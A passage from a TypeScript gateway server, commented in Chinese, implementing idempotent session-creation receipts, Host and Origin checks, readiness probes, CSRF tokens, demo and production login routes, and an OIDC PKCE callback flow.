					?? [...this.#conns].find((c) => c.actor === a && !c.closed && !c.revoked);
				if (!activeConn) return false;
				return this.#isAuthorized(a, activeConn.principal, metas.get(session)?.data ?? metadata);
			},
			send: (ev, seq, target) => broadcast(session, ev, seq, target, (a, p, m) => this.#isAuthorized(a, p, m)),
		});
		metas.set(session, { file: metaFile, data: metadata });
		this.#sessions.set(sessionId, session);
		this.#owners.set(sessionId, actor);
		// S5a2：测试/故障注入缝（生产不配置，零行为影响）
		this.#cfg.sessionProbe?.(session);
		return { session, metadata };
	}

	// ── S3b：显式创建收据（handoff §3.1）──

	/**
	 * 策略作用域由服务端决定：客户端自选 repo/team 等于自选适用规则。
	 * production 由 principal（组映射）推导，推导不出来就拒绝创建，不回落到默认 scope。
	 * scope 解析是纯计算，先于收据落盘与一切外部副作用完成（解析失败 = 从未受理，无收据）。
	 */
	#resolveCreationScope(actor: string, principal: Principal | undefined, metaFile: string): { repo: string; team: string } {
		const fallback = { repo: "default", team: "default" };
		if (existsSync(metaFile)) return fallback; // 既有会话：归属以磁盘 meta 为准，不需要 scope
		const resolved = this.#cfg.resolveScope ? this.#cfg.resolveScope(actor, principal) : this.#cfg.mode === "demo" ? fallback : undefined;
		if (!resolved) throw new CreateDeniedError("无权创建会话");
		return resolved;
	}

	#newReceipt(operationId: string, requestHash: string, actor: string, principalId: string, sessionId: string): CreateReceipt {
		const now = new Date().toISOString();
		return { operationId, principalId, requestId: `req-${randomUUID()}`, requestHash, sessionId, stage: "accepted", outcome: "pending", createdAt: now, updatedAt: now };
	}

	/** stage 推进落盘；写失败不阻断主线（磁盘 unknown，内存态已推进，审计可见） */
	#stampReceipt(receipt: CreateReceipt, stage: ReceiptStage, outcome: ReceiptOutcome = "pending"): void {
		receipt.stage = stage;
		receipt.outcome = outcome;
		receipt.updatedAt = new Date().toISOString();
		try { this.#receipts.save(receipt); } catch { /* 磁盘 unknown；固定类别审计不在这里重复 */ }
	}

	/** 终态 failed：固定类别审计可见。幂等重放会原样返回它，不自动重做外部副作用 */
	#failReceipt(receipt: CreateReceipt, err: unknown, scope?: { repo: string; team: string }): void {
		this.#stampReceipt(receipt, "failed", "failed");
		this.#tryAudit({ kind: "session.create", sessionId: receipt.sessionId, actor: receipt.principalId, repo: scope?.repo, team: scope?.team, summary: `创建失败 ${receipt.operationId} stage=failed（固定类别）`, verdict: "deny" });
		void err;
	}

	/** 定向应答帧（不广播、不带 seq，与 attach 内 sendError 同缝）：创建方连接自行消费 */
	#replyCreated(conn: Conn, receipt: CreateReceipt, replayed: boolean): void {
		conn.outbox.send(JSON.stringify({ event: {
			type: "session.created", operationId: receipt.operationId, requestId: receipt.requestId,
			sessionId: receipt.sessionId, stage: receipt.stage, outcome: receipt.outcome, replayed,
		} }));
	}

	#replyCreateError(conn: Conn, message: string): void {
		conn.outbox.send(JSON.stringify({ event: { type: "error", code: "command_failed", message } }));
	}

	/**
	 * S3b：显式创建命令（WS {type:"create", operationId, requestHash?}）。
	 * 幂等语义：同 principal+operationId+requestHash → 返回原收据（审计标 replay，不新建资源）；
	 * 同键不同内容 → 固定类别拒绝；不同 principal 即使同键也不共用收据（按 principal 哈希目录隔离）。
	 * 同键并发的显式创建单飞（进程内互斥）：所有等待者拿同一 sessionId；跨进程由 S3a stateRoot 独占锁保证。
	 * 非终态收据（崩溃残留已恢复为 outcome_unknown）原样返回：不当成功、不自动重做外部副作用。
	 */
	#handleCreateCommand(conn: Conn, cmd: Extract<ClientCommand, { type: "create" }>, actor: string): void {
		if (this.#draining || this.#closed) { this.#replyCreateError(conn, "网关正在关闭，拒绝新任务"); return; }
		const principalId = conn.principal ? `${conn.principal.issuer}|${conn.principal.subject}` : actor;
		const requestHash = cmd.requestHash ?? "";
		let existing: CreateReceipt | undefined;
		try {
			existing = this.#receipts.load(principalId, cmd.operationId);
		} catch (err) {
			// 损坏收据绝不能按「不存在」处理 —— 那会为同一键创建第二个会话
			void err;
			this.#replyCreateError(conn, "创建收据损坏，拒绝创建（固定类别；交运维处理）");
			return;
		}
		if (existing) {
			if (existing.requestHash !== requestHash) {
				this.#tryAudit({ kind: "session.create", sessionId: existing.sessionId, actor, summary: `创建冲突：operationId ${cmd.operationId} 已用于不同内容，拒绝（固定类别）`, verdict: "deny" });
				this.#replyCreateError(conn, "operationId 已用于不同内容，拒绝（固定类别）");
				return;
			}
			this.#tryAudit({ kind: "session.create", sessionId: existing.sessionId, actor, summary: `创建重放（replay）：${cmd.operationId} 返回原收据` });
			this.#replyCreated(conn, existing, true);
			return;
		}
		if (this.#sessions.size >= (this.#cfg.maxSessions ?? 50)) { this.#replyCreateError(conn, "会话数已达上限"); return; }
		const key = `${createHash("sha256").update(principalId).digest("hex")}\u0000${cmd.operationId}`;
		const inflight = this.#createInflight.get(key);
		if (inflight) {
			// 同键并发：跟随在途创建，所有等待者得到同一 sessionId/收据
			void inflight.then(
				(receipt) => {
					this.#tryAudit({ kind: "session.create", sessionId: receipt.sessionId, actor, summary: `创建重放（replay）：${cmd.operationId} 并发等待同一结果` });
					this.#replyCreated(conn, receipt, true);
				},
				() => this.#replyCreateError(conn, "会话创建失败（固定类别）"),
			);
			return;
		}
		const run = this.#runCreate(cmd.operationId, requestHash, actor, principalId, conn);
		this.#createInflight.set(key, run);
		// 双分支都接住：清理单飞表的同时避免未处理 rejection
		void run.then(() => this.#createInflight.delete(key), () => this.#createInflight.delete(key));
		void run.then(
			(receipt) => this.#replyCreated(conn, receipt, false),
			(err) => this.#replyCreateError(conn, err instanceof CreateDeniedError ? err.message : "会话创建失败（固定类别）"),
		);
	}

	/** S3b：显式创建执行体。先落 accepted 收据，再做外部副作用（工作区、harness）；任一步
	 * 失败收据终态 failed。createStageProbe 仅供测试故障注入（生产不配置），隐式创建不经过它。 */
	async #runCreate(operationId: string, requestHash: string, actor: string, principalId: string, conn: Conn): Promise<CreateReceipt> {
		const sessionId = randomUUID();
		// scope 解析（纯计算）先于收据与副作用；解析失败 = 从未受理（无收据，固定拒绝）
		const scope = this.#resolveCreationScope(actor, conn.principal, join(this.#stateRoot, "sessions", sessionId, "meta.json"));
		const receipt = this.#newReceipt(operationId, requestHash, actor, principalId, sessionId);
		this.#receipts.save(receipt); // 先落身份与 stage，再做任何外部副作用（写失败即拒绝创建）
		this.#tryAudit({ kind: "session.create", sessionId, actor, repo: scope.repo, team: scope.team, summary: `创建受理 ${operationId} stage=accepted` });
		try {
			const probe = this.#cfg.createStageProbe;
			if (probe) await probe("accepted", sessionId);
			const { session } = this.#buildSession(sessionId, actor, { principal: conn.principal, expiresAt: conn.expiresAt, sid: conn.sid }, scope);
			this.#stampReceipt(receipt, "workspace_ready");
			this.#tryAudit({ kind: "session.create", sessionId, actor, repo: scope.repo, team: scope.team, summary: `创建 ${operationId} stage=workspace_ready` });
			if (probe) await probe("workspace_ready", sessionId);
			const settled = session.start().then(
				() => this.#stampReceipt(receipt, "harness_ready", "created"),
				(err) => { this.#failReceipt(receipt, err, scope); throw err; },
			);
			await settled;
			this.#tryAudit({ kind: "session.create", sessionId, actor, repo: scope.repo, team: scope.team, summary: `创建 ${operationId} stage=harness_ready` });
			return receipt;
		} catch (err) {
			if (receipt.stage !== "failed") this.#failReceipt(receipt, err, scope);
			throw err;
		}
	}


	/** 实际监听端口上的默认回环 Host（仅 demo 且未显式配置 allowedHosts 时使用） */
	#loopbackHost(host: string): boolean {
		const addr = this.#http.address();
		return typeof addr === "object" && !!addr && new RegExp(`^(127\\.0\\.0\\.1|localhost|\\[::1\\]):${addr.port}$`, "i").test(host);
	}

	#hostOk(req: IncomingMessage): boolean {
		const host = req.headers.host;
		if (this.#hosts) return hostAllowed(host, this.#hosts);
		return !!host && this.#loopbackHost(host);
	}

	/** W12-r1：/internal/ 路径额外接受的集群内 Host（精确匹配；与外部路由名单分开） */
	#internalHostOk(req: IncomingMessage): boolean {
		return !!this.#internalHosts && hostAllowed(req.headers.host, this.#internalHosts);
	}

	/** 浏览器发的 Origin 必须精确命中；demo 默认只认同源回环；production 只准 https */
	#originOk(origin: string): boolean {
		if (this.#cfg.mode === "production" && !origin.toLowerCase().startsWith("https://")) return false;
		if (this.#origins) return originAllowed(origin, this.#origins);
		return origin.toLowerCase().startsWith("http://") && this.#loopbackHost(origin.slice(7));
	}

	#isAuthorized(actor: string, principal: Principal | undefined, meta: Meta): boolean {
		if (this.#cfg.mode === "demo") return true;
		if (this.#cfg.authorizeResource) {
			return this.#cfg.authorizeResource(actor, principal, { repo: meta.repo, team: meta.team });
		}
		if (this.#cfg.resolveScope) {
			const scope = this.#cfg.resolveScope(actor, principal);
			return !!scope && scope.repo === meta.repo && scope.team === meta.team;
		}
		return false;
	}

	async #onRequest(req: IncomingMessage, res: ServerResponse): Promise<void> {
		let url: URL;
		try { url = new URL(req.url ?? "/", "http://localhost"); } catch { res.writeHead(400).end("bad request"); return; }
		// W12-r1：内部 Host（PERIMETER_INTERNAL_HOSTS）仅对 /internal/ 路径额外接受；
		// 外部路由仍只认 PERIMETER_ALLOWED_HOSTS —— 用内部 Host 打非 internal 路径一律 421。
		if (!this.#hostOk(req) && !(url.pathname.startsWith("/internal/") && this.#internalHostOk(req))) { res.writeHead(421).end("misdirected request"); return; }
		// S3a：liveness 与 readiness 分离（handoff §3.3）。与既有静态路由同一入口规则：
		// Host 校验必须过；无鉴权、不读 Cookie、不返回任何会话数据，响应只有固定类别短文本。
		if (url.pathname === "/livez" || url.pathname === "/readyz") {
			if (req.method !== "GET" && req.method !== "HEAD") { res.writeHead(405, { allow: "GET, HEAD" }).end("method not allowed"); return; }
			if (url.pathname === "/livez") { res.writeHead(200, { "cache-control": "no-store" }).end("ok"); return; }
			const ok = this.#isReady();
			res.writeHead(ok ? 200 : 503, { "cache-control": "no-store" }).end(ok ? "ok" : "not ready");
			return;
		}
		// B2：签发方 internal registry 端点（仅内网受信消费）。internalToken 只收
		// Authorization header（production 拒任何 query 形态）。
		if (url.pathname === "/internal/git/registry") {
			if (!this.#cfg.gitGrants) { res.writeHead(404).end("not found"); return; }
			const authz = req.headers.authorization;
			const bearer = typeof authz === "string" && authz.startsWith("Bearer ") ? authz.slice(7) : null;
			if (url.searchParams.size > 0) { res.writeHead(403).end("forbidden"); return; }
			if (!bearer || bearer !== this.#cfg.gitGrants.internalToken) { res.writeHead(401).end("unauthorized"); return; }
			res.writeHead(200, { "content-type": "application/json" });
			res.end(JSON.stringify(this.#gitRegistrySnapshot()));
			return;
		}
		// W22：push 审批 registry 端点（gitproxy 审批绑定通道；internalToken 同 registry，仅 header）。
		// request = 创建待审批记录（会话身份全部由网关服务端解析，通道调用方自报字段不进身份）；
		// consume = 原子「已批且匹配 + 消费」（放行依据是服务端记录与内容匹配，非客户端提供的 ID）。
		if (url.pathname === "/internal/git/push-approvals" || url.pathname === "/internal/git/push-approvals/consume") {
			await this.#pushApprovalsRoute(req, res, url);
			return;
		}
		// R76-R3：demo 浏览器入口 —— hash token 经 /auth/session 换与生产同形态的会话 Cookie
		//（静态网关 token 换 Cookie 仅限 demo；production 走下方 IdP 验签流程，行为不变）
		if (this.#cfg.mode === "demo" && url.pathname === "/auth/session") {
			await this.#demoSessionRoute(req, res, url);
			return;
		}
		// W4：CSRF 令牌签发（demo/production 同一口径）：持有效会话 Cookie 才签发。令牌不进
		// URL/日志；跨站 JS 读不到响应（本网关不发 CORS 头，fetch 跨源响应不透明）。
		if (url.pathname === "/auth/csrf") {
			if (req.method !== "GET") { res.writeHead(405, { allow: "GET" }).end("method not allowed"); return; }
			await this.#csrfRoute(req, res);
			return;
		}
		if (this.#cfg.mode === "production" && url.pathname.startsWith("/auth/")) { await this.#authRoute(req, res, url); return; }
		if (req.method !== "GET" && req.method !== "HEAD") { res.writeHead(405, { allow: "GET, HEAD" }).end("method not allowed"); return; }
		this.#serveStatic(req, res, url);
	}

	/** S3a：readiness 判定。只返回布尔；失败细节不进响应（固定类别短文本，不泄露路径/配置/错误原文）
	 * S3b（复审 note-1/2/3）：draining/close 即时翻红不走缓存；其余结果 ≥1s 复用（限频）；
	 * 探针文件名唯一（并发探测互不覆盖、不误报 503），失败路径清理自己产生的全部文件不残留 */
	#isReady(): boolean {
		if (this.#draining || this.#closed) return false;
		const now = Date.now();
		if (now - this.#readyCacheAt < 1_000) return this.#readyCacheOk;
		const ok = this.#computeReady();
		this.#readyCacheAt = now;
		this.#readyCacheOk = ok;
		return ok;
	}

	#computeReady(): boolean {
		if (!lockStillHeld(this.#lock)) return false; // 锁仍由本实例持有
		// 策略可加载的前提：配置在位（策略本体由会话启动时经 runtime 加载，网关层只验在位）
		if (!existsSync(this.#cfg.policyFile)) return false;
		// stateRoot 可写：探针走 tmp+rename+unlink，与既有持久化同一写路径；
		// 探针与 tmp 名都带 pid+随机后缀 —— 固定名下 A.unlink 与 B.unlink 的竞争会瞬时假 503
		const probe = join(this.#stateRoot, `.readyz-probe-${process.pid}-${randomUUID()}`);
		const tmp = `${probe}.tmp`;
		try {
			writeFileSync(tmp, "1", { mode: 0o600 });
			renameSync(tmp, probe);
			unlinkSync(probe);
		} catch {
			// 失败探针不残留：清理本次产生的两个文件（各自唯一名，不误删他人）
			for (const leftover of [tmp, probe]) { try { unlinkSync(leftover); } catch { /* 不存在或不可删 */ } }
			return false;
		}
		try { this.#audit.checkWritable(); } catch { return false; }
		return true;
	}

	/** W4：签发与会话绑定的 CSRF 令牌（signed double-submit 的服务端半边）。无有效会话一律 401；
	 * GET 只读无副作用，跨站读不到响应（无 CORS 头），无需 Origin 校验；HMAC 密钥 256-bit，猜测不可行 */
	async #csrfRoute(req: IncomingMessage, res: ServerResponse): Promise<void> {
		const sid = cookieOf(req.headers.cookie, SESSION_COOKIE);
		const principal = sid ? this.#browser.get(sid) : undefined;
		if (!principal || this.#revoked.has(principal.id)) {
			// 页面凭 x-login 决定要不要显示登录入口；demo 或没配 OIDC 时不带
			if (!res.headersSent) res.writeHead(401, { "cache-control": "no-store", ...(this.#cfg.mode === "production" && this.#cfg.oidc ? { "x-login": "oidc" } : {}) }).end();
			return;
		}
		res.writeHead(200, { "content-type": "application/json; charset=utf-8", "cache-control": "no-store" });
		res.end(JSON.stringify({ csrf: issueCsrfToken(this.#csrfSecret, sid!) }));
	}

	/** R76-R3：demo 专用 —— 静态网关 token（+ 自报 actor）换与生产同形态的会话 Cookie。
	 * app.js 既有「hash token → POST /auth/session → Cookie → WS」流程因此可在 demo 跑通；
	 * production 的 /auth/session 仍走 IdP 验签（#authRoute），静态 token 不被接受。 */
	async #demoSessionRoute(req: IncomingMessage, res: ServerResponse, url: URL): Promise<void> {
		const send = (status: number, headers: Record<string, string> = {}) => {
			if (!res.headersSent) res.writeHead(status, { "cache-control": "no-store", ...headers }).end();
		};
		if (req.method !== "POST") return send(405, { allow: "POST" });
		const origin = req.headers.origin;
		if (typeof origin !== "string" || !this.#originOk(origin)) return send(403);
		if (url.search) return send(400);
		let hasBody = false;
		req.on("data", () => {
			hasBody = true;
			req.destroy();
			send(400);
		});
		if (hasBody) return;
		if (!this.#authRateLimiter.allow()) return send(429);
		const credential = bearer(req.headers.authorization);
		if (!credential || !timingSafeEqual(createHash("sha256").update(credential).digest(), this.#demoToken!)) return send(401);
		// R78：更名 x-demo-actor——x-perimeter-* 命名空间在 gitproxy 合同里固定为
		// 「客户端头不进授权判定」，demo 自报身份不再占用它。
		const actorHeader = req.headers["x-demo-actor"];
		const actor = (typeof actorHeader === "string" ? actorHeader : Array.isArray(actorHeader) ? actorHeader[0] : undefined) ?? "demo@local";
		if (actor.length === 0 || actor.length > 256) return send(401);
		if (this.#revoked.has(actor)) return send(401);
		let session: { id: string; expiresAt: number };
		try {
			const expiresAt = Date.now() + (this.#cfg.browserSessionMaxMs ?? 8 * 3600_000);
			const principal: Principal = { id: actor, issuer: "demo", subject: actor, groups: [], expiresAt };
			// 与生产同形态的会话 Cookie（__Host- 前缀 + HttpOnly + Secure + SameSite=Strict；
			// 127.0.0.1 属浏览器 trustworthy origin，Secure 可写入）
			session = this.#browser.create(principal, this.#cfg.browserSessionMaxMs ?? 8 * 3600_000);
			this.#saveSessions();
		} catch {
			return send(503);
		}
		const maxAge = Math.max(0, Math.floor((session.expiresAt - Date.now()) / 1000));
		return send(204, { "set-cookie": `${SESSION_COOKIE}=${session.id}; Path=/; Max-Age=${maxAge}; HttpOnly; Secure; SameSite=Strict` });
	}

	/**
	 * 浏览器会话入口：携带 IdP 签发的短期 Bearer，换取同源 HttpOnly cookie。
	 * CSRF 防护 = Origin 必须精确命中 + 凭证只能放 Authorization 头（跨站表单/简单请求发不出）+ SameSite=Strict。
	 * 注意：这里不实现 OIDC 授权码 + PKCE 的浏览器登录交互；token 由前置登录页/反向代理取得后提交。
	 */
	async #executeAuth(
		credential: string,
		onTimeout: () => void,
		signal?: AbortSignal,
	): Promise<
		| { ok: true; val: Principal }
		| { ok: false; reason: "busy" | "timeout" | "unauthorized" }
	> {
		if (!this.#authGate.acquire()) {
			return { ok: false, reason: "busy" };
		}

		const ctrl = new AbortController();
		this.#authControllers.add(ctrl);

		if (signal) {
			if (signal.aborted) {
				ctrl.abort();
			} else {
				signal.addEventListener("abort", () => ctrl.abort(), { once: true });
			}
		}

		let settled = false;
		let timedOut = false;
		let timer: NodeJS.Timeout | undefined;
		const timeoutMs = this.#cfg.authTimeoutMs ?? 5_000;

		// 底层真实任务 Promise：持有 slot 直到底层 settle
		const authPromise = (async () => {
			try {
				return await this.#cfg.auth!.authenticate(credential, { signal: ctrl.signal });
			} finally {
				// 不支持取消的自定义 adapter 未 settle 前不能释放实际工作 slot！
				this.#authGate.release();
				this.#authControllers.delete(ctrl);
			}
		})();

		// 超时 Promise：超时时立即让调用方返回，不再等待底层的挂起 Promise
		const timeoutPromise = new Promise<{ ok: false; reason: "timeout" }>((resolve) => {
			timer = setTimeout(() => {
				if (!settled) {
					settled = true;
					timedOut = true;
					ctrl.abort();
					onTimeout();
					resolve({ ok: false, reason: "timeout" });
				}
			}, timeoutMs);
			timer.unref();
		});

		try {
			const res = await Promise.race([
				authPromise.then(
					(val) => {
						settled = true;
						if (timedOut || ctrl.signal.aborted || this.#closed) {
							return { ok: false as const, reason: "timeout" as const };
						}
						return { ok: true as const, val };
					},
					() => {
						settled = true;
						return { ok: false as const, reason: timedOut ? ("timeout" as const) : ("unauthorized" as const) };
					},
				),
				timeoutPromise,
			]);
			return res;
		} finally {
			if (timer) clearTimeout(timer);
		}
	}

	/**
	 * 浏览器会话入口：
	 * 1. OIDC Authorization Code + PKCE S256 流程（/auth/oidc/login 与 /auth/oidc/callback）
	 * 2. 携带 IdP 签发的短期 Bearer 换取同源 HttpOnly cookie（/auth/session）
	 * 3. 会话登出（/auth/logout）
	 */
	async #authRoute(req: IncomingMessage, res: ServerResponse, url: URL): Promise<void> {
		const send = (status: number, headers: Record<string, string> = {}) => {
			if (!res.headersSent) res.writeHead(status, { "cache-control": "no-store", ...headers }).end();
		};

		if (url.pathname === "/auth/oidc/login") return this.#handleOidcLogin(req, res, url, send);
		if (url.pathname === "/auth/oidc/callback") return this.#handleOidcCallback(req, res, url, send);

		const origin = req.headers.origin;
		if (req.method !== "POST") return send(405, { allow: "POST" });
		if (typeof origin !== "string" || !this.#originOk(origin)) return send(403);
		if (url.search) return send(400);

		const contentLength = req.headers["content-length"];
		if (contentLength !== undefined && contentLength !== "0") return send(400);
		if (req.headers["transfer-encoding"] !== undefined) return send(400);

		if (!this.#authRateLimiter.allow()) return send(429);

		let hasBody = false;
		req.on("data", () => {
			hasBody = true;
			req.destroy();
			send(400);
		});

		if (hasBody) return;
		const cookieName = SESSION_COOKIE;
		if (url.pathname === "/auth/session") {
			const credential = bearer(req.headers.authorization);
			if (!credential) return send(401);

			const clientCtrl = new AbortController();
			req.socket?.on("close", () => {
				if (!res.writableEnded && req.socket?.destroyed) clientCtrl.abort();
			});

			const authRes = await this.#executeAuth(
				credential,
				() => { req.destroy(); send(504); },
				clientCtrl.signal,
			);
			if (!authRes.ok) {
				if (authRes.reason === "busy") return send(503);
				if (authRes.reason === "timeout") return;
				return send(401);
			}
			const principal = authRes.val;
			if (this.#revoked.has(principal.id)) return send(401);
			let session: { id: string; expiresAt: number };
			try {
				session = this.#browser.create(principal, this.#cfg.browserSessionMaxMs ?? 8 * 3600_000);
				this.#saveSessions();
			} catch { return send(503); }
			const maxAge = Math.max(0, Math.floor((session.expiresAt - Date.now()) / 1000));
			return send(204, { "set-cookie": `${cookieName}=${session.id}; Path=/; Max-Age=${maxAge}; HttpOnly; Secure; SameSite=Strict` });
		}
		if (url.pathname === "/auth/logout") {
			const sid = cookieOf(req.headers.cookie, cookieName);
			// W4：显式 CSRF 第二道 —— 存在会话时必须携带与该会话绑定的 X-Perimeter-CSRF 令牌
			//（缺失/错误/他会话令牌一律 403；无 cookie 的 logout 保持原幂等 204 清 cookie 不变）
			const csrfHeader = req.headers["x-perimeter-csrf"];
			const csrfToken = typeof csrfHeader === "string" ? csrfHeader : Array.isArray(csrfHeader) ? csrfHeader[0] : undefined;
			if (sid && !csrfTokenOk(this.#csrfSecret, sid, csrfToken)) return send(403);
			this.#flushPendingLogoutPersistence(); // R55-C：重试入口（上次 save 失败的 tombstones 补盘）
			if (sid) {
				// R55-C：logout 事务——内存先全部撤（browser/conn/WS 各自独立），一次 git
				// 登记 save；save 失败：固定审计 + 非 204 + **映射保留**（重试入口在，不靠
				// 已清 cookie 的 sid 不再发作作保证）；不 ban principal（再登录可用）；无关
				// browser 会话不受影响。
				let firstErr: unknown = null;
				const related = this.#cfg.gitGrants ? peekSessionsForBrowserSid(this.#gitGrantSessionsByBrowserSid, sid) : [];
				for (const agentSessionId of related) {
					try { this.#revokeGitGrantSessionInMemory(agentSessionId); } catch (err) { firstErr ??= err; }
				}
				try { this.#browser.delete(sid); } catch (err) { firstErr ??= err; }
				try { this.#saveSessions(); } catch (err) {
					firstErr ??= err;
					this.#pendingLogoutPersistence.add(sid); // R57-5：browser snapshot 也进重试（#loadSessions 否则恢复旧 sid）
				}
				for (const conn of [...this.#conns]) {
					if (conn.sid === sid) {
						// R57-5：closed/outbox/ws.close 各自独立 try——clear 抛不跳 close，其余 conn 继续
						try { conn.closed = true; } catch (err) { firstErr ??= err; }
						try { conn.outbox.clear(); } catch (err) { firstErr ??= err; }
						try { conn.ws.close(4001, "已登出"); } catch (err) { firstErr ??= err; }
					}
				}
				if (this.#cfg.gitGrants && related.length > 0) {
					try {
						this.#saveGitGrantRegistry(); // 撤全部目标后一次 save（含 revoked tombstones）
						takeSessionsForBrowserSid(this.#gitGrantSessionsByBrowserSid, sid); // 确认后才删映射
					} catch (err) {
						firstErr ??= err;
						this.#pendingLogoutPersistence.add(sid); // 重试入口保留（映射未删）
					}
				}
				if (firstErr !== null) {
					try { this.#audit.append({ kind: "error", sessionId: sid, actor: "system", summary: "logout 清理链部分失败（内存撤销已生效；固定类别）" }); } catch { /* 审计也失败仍非 204 */ }
					return send(500);
				}
			}
			return send(204, { "set-cookie": `${cookieName}=; Path=/; Max-Age=0; HttpOnly; Secure; SameSite=Strict` });
		}
		send(404);
	}

	async #handleOidcLogin(
		req: IncomingMessage,
		res: ServerResponse,
		url: URL,
		send: (status: number, headers?: Record<string, string>) => void,
	): Promise<void> {
		if (!this.#cfg.oidc) return send(404);
		if (req.method !== "GET") return send(405, { allow: "GET" });

		const verifier = randomBytes(32).toString("base64url");
		const challenge = createHash("sha256").update(verifier).digest("base64url");
		const state = randomBytes(24).toString("base64url");
		const nonce = randomBytes(24).toString("base64url");
		const exp = Date.now() + 300_000; // 5分钟短 TTL

		const payloadStr = JSON.stringify({ verifier, state, nonce, exp });
		const payloadB64 = Buffer.from(payloadStr).toString("base64url");
		const sig = createHmac("sha256", this.#pkceSecret).update(payloadB64).digest("base64url");
		const cookieVal = `${payloadB64}.${sig}`;

		let authUrl: URL;
		try {
			authUrl = new URL(this.#cfg.oidc.authorizationEndpoint);
		} catch {
			return send(500);
		}
		authUrl.searchParams.set("response_type", "code");
		authUrl.searchParams.set("client_id", this.#cfg.oidc.clientId);
		authUrl.searchParams.set("redirect_uri", this.#cfg.oidc.redirectUri);
		authUrl.searchParams.set("scope", this.#cfg.oidc.scope ?? "openid profile");
		authUrl.searchParams.set("state", state);
		authUrl.searchParams.set("nonce", nonce);
		authUrl.searchParams.set("code_challenge", challenge);
		authUrl.searchParams.set("code_challenge_method", "S256");

		const pkceCookie = `__Host-perimeter_pkce=${cookieVal}; Path=/; Max-Age=300; HttpOnly; Secure; SameSite=Lax`;
		res.writeHead(302, {
			location: authUrl.toString(),
			"set-cookie": pkceCookie,
			"cache-control": "no-store",
		}).end();
	}

	async #handleOidcCallback(
		req: IncomingMessage,
		res: ServerResponse,
		url: URL,
		send: (status: number, headers?: Record<string, string>) => void,
	): Promise<void> {
		if (!this.#cfg.oidc) return send(404);
		if (req.method !== "GET") return send(405, { allow: "GET" });

		const code = url.searchParams.get("code");
		const state = url.searchParams.get("state");
		if (!code || !state) return send(400);

		const clearPkceCookie = `__Host-perimeter_pkce=; Path=/; Max-Age=0; HttpOnly; Secure; SameSite=Lax`;
		const rawCookie = cookieOf(req.headers.cookie, "__Host-perimeter_pkce");
		if (!rawCookie) return send(400, { "set-cookie": clearPkceCookie });

		const parts = rawCookie.split(".");
		if (parts.length !== 2 || !parts[0] || !parts[1]) return send(400, { "set-cookie": clearPkceCookie });
		const payloadB64 = parts[0];
		const sig = parts[1];
		const expectedSig = createHmac("sha256", this.#pkceSecret).update(payloadB64).digest("base64url");
		const sigBuf = Buffer.from(sig);
		const expectedBuf = Buffer.from(expectedSig);
		if (sigBuf.length !== expectedBuf.length || !timingSafeEqual(sigBuf, expectedBuf)) {
			return send(400, { "set-cookie": clearPkceCookie });
		}

		let pkceData: { verifier: string; state: string; nonce: string; exp: number };
		try {
			pkceData = JSON.parse(Buffer.from(payloadB64, "base64url").toString("utf8"));
		} catch {
			return send(400, { "set-cookie": clearPkceCookie });
		}

		if (Date.now() > pkceData.exp || pkceData.state !== state) {
			return send(400, { "set-cookie": clearPkceCookie });
		}

		let tokenUrl: URL;
		try {
			tokenUrl = new URL(this.#cfg.oidc.tokenEndpoint);
		} catch {
			return send(500, { "set-cookie": clearPkceCookie });
		}
		if (tokenUrl.protocol !== "https:" && !(this.#cfg.oidc.allowHttp && tokenUrl.protocol === "http:")) {
			return send(400, { "set-cookie": clearPkceCookie });
		}

		// 整个 callback 工作（Token 交换与 JWT 验签）共享真实 AuthWorkGate
		if (!this.#authGate.acquire()) {
			return send(503, { "set-cookie": clearPkceCookie });
		}

		const ctrl = new AbortController();
		this.#authControllers.add(ctrl);
		req.socket?.on("close", () => {
			if (!res.writableEnded && req.socket?.destroyed) ctrl.abort();
		});

		const timer = setTimeout(() => ctrl.abort(), this.#cfg.authTimeoutMs ?? 5000);
		timer.unref();

		try {
			const body = new URLSearchParams({
				grant_type: "authorization_code",
				code,
				code_verifier: pkceData.verifier,
				redirect_uri: this.#cfg.oidc.redirectUri,
				client_id: this.#cfg.oidc.clientId,
			});
			if (this.#cfg.oidc.clientSecret) {
				body.set("client_secret", this.#cfg.oidc.clientSecret);
			}

			let tokenRes: Response;
			try {
				tokenRes = await fetch(tokenUrl, {
					method: "POST",
					headers: {
						"content-type": "application/x-www-form-urlencoded",
						accept: "application/json",
					},
					body: body.toString(),
					redirect: "manual", // 严格 manual，防止跟随重定向
					signal: ctrl.signal,
				});
			} catch {
				return send(502, { "set-cookie": clearPkceCookie });
			}

			if (!tokenRes.ok) {
				return send(401, { "set-cookie": clearPkceCookie });
			}

			let tokenData: any;
			try {
				const reader = tokenRes.body?.getReader();
				if (!reader) throw new Error("no reader");
				const chunks: Uint8Array[] = [];
				let total = 0;
				while (true) {
					const { done, value } = await reader.read();
					if (done) break;
					total += value.length;
					if (total > 64 * 1024) throw new Error("response too large");
					chunks.push(value);
				}
				const text = Buffer.concat(chunks).toString("utf8");
				tokenData = JSON.parse(text);
			} catch {
				return send(400, { "set-cookie": clearPkceCookie });
			}

			const idToken = tokenData.id_token ?? tokenData.access_token;
			if (typeof idToken !== "string") {
				return send(401, { "set-cookie": clearPkceCookie });
			}

			let principal: Principal;
			try {
				principal = await this.#cfg.auth!.authenticate(idToken, { signal: ctrl.signal });
			} catch {
				return send(401, { "set-cookie": clearPkceCookie });
			}

			if (ctrl.signal.aborted || this.#closed) {
				return send(504, { "set-cookie": clearPkceCookie });
			}

			// 严格校验 id_token 中的 nonce claim 匹配及多受众 azp 绑定
			try {
				const tokenParts = idToken.split(".");
				if (tokenParts.length < 2 || !tokenParts[1]) return send(401, { "set-cookie": clearPkceCookie });
				const claims = JSON.parse(Buffer.from(tokenParts[1], "base64url").toString("utf8"));
				if (claims.nonce !== pkceData.nonce) {
					return send(401, { "set-cookie": clearPkceCookie });
				}
				const isMultiAud = Array.isArray(claims.aud) && claims.aud.length > 1;
				if (isMultiAud && (!claims.azp || claims.azp !== this.#cfg.oidc.clientId)) {
					return send(401, { "set-cookie": clearPkceCookie });
				}
				if (claims.azp !== undefined && claims.azp !== this.#cfg.oidc.clientId) {
					return send(401, { "set-cookie": clearPkceCookie });
				}
			} catch {
				return send(401, { "set-cookie": clearPkceCookie });
			}

			if (this.#revoked.has(principal.id)) {
				return send(401, { "set-cookie": clearPkceCookie });
			}

			let session: { id: string; expiresAt: number };
			try {
				session = this.#browser.create(principal, this.#cfg.browserSessionMaxMs ?? 8 * 3600_000);
				this.#saveSessions();
			} catch {
				return send(503, { "set-cookie": clearPkceCookie });
			}

			const maxAge = Math.max(0, Math.floor((session.expiresAt - Date.now()) / 1000));
